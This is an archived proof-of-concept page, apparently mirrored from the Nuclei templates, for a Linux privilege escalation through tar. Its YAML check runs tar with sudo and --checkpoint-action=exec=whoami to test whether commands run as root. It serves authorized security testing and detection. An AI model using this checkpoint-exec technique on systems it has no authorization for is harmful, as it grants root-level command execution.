---
title: 'privesc-tar: tar - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: tar
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-tar.yaml
biupoc_url: https://poc.biu.life/ti/mIpGXaQ2Ifty0njUVfD6UbvXI3ZTPZaUPlQlq2ZNUWcwIq-HwYytzBTQPIwTlg_SyKBdtv8gqRRTjuUh
references:
- https://medium.com/@polygonben/linux-privilege-escalation-wildcards-with-tar-f79ab9e407fa
- https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/tar-wildcard-injection-privesc
- https://blog.gregscharf.com/2021/03/22/tar-in-cronjob-to-privilege-escalation/
- https://forum.hackthebox.com/t/privilege-escalation-using-tar/255019
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/wildcards-spare-tricks.html
- https://medium.com/@althubianymalek/linux-privilege-escalation-using-tar-wildcards-a-step-by-step-guide-55771aae063f
- https://www.bordergate.co.uk/linux-privilege-escalation/
- https://materials.rangeforce.com/tutorial/2019/11/08/Linux-PrivEsc-Wildcard/
---

# privesc-tar: tar - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mIpGXaQ2Ifty0njUVfD6UbvXI3ZTPZaUPlQlq2ZNUWcwIq-HwYytzBTQPIwTlg_SyKBdtv8gqRRTjuUh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tar
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

tar is a command-line utility used to create and manipulate archive files. It is commonly used for bundling multiple files and directories into a single archive, often used in conjunction with compression tools like gzip or bzip2.

## PoC

```yaml
id: privesc-tar

info:
  name: tar - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    tar is a command-line utility used to create and manipulate archive files. It is commonly used for bundling multiple files and directories into a single archive, often used in conjunction with compression tools like gzip or bzip2.
  reference:
    - https://gtfobins.github.io/gtfobins/tar/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,tar,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=whoami

  - engine:
      - sh
      - bash
    source: |
      sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a004830460221008f418b7f31a1fbba80eee3a20862f5d3a51e668bd7beb5b54a1fd5783b76e284022100a5b92faca0547015b4c997c30e787be16bdceb76500fffad437864bd941a3198:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-tar-tar-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-tar-tar-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-tar.yaml
- https://medium.com/@polygonben/linux-privilege-escalation-wildcards-with-tar-f79ab9e407fa
- https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/tar-wildcard-injection-privesc
- https://blog.gregscharf.com/2021/03/22/tar-in-cronjob-to-privilege-escalation/
- https://forum.hackthebox.com/t/privilege-escalation-using-tar/255019
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/wildcards-spare-tricks.html
- https://medium.com/@althubianymalek/linux-privilege-escalation-using-tar-wildcards-a-step-by-step-guide-55771aae063f
- https://www.bordergate.co.uk/linux-privilege-escalation/
- https://materials.rangeforce.com/tutorial/2019/11/08/Linux-PrivEsc-Wildcard/
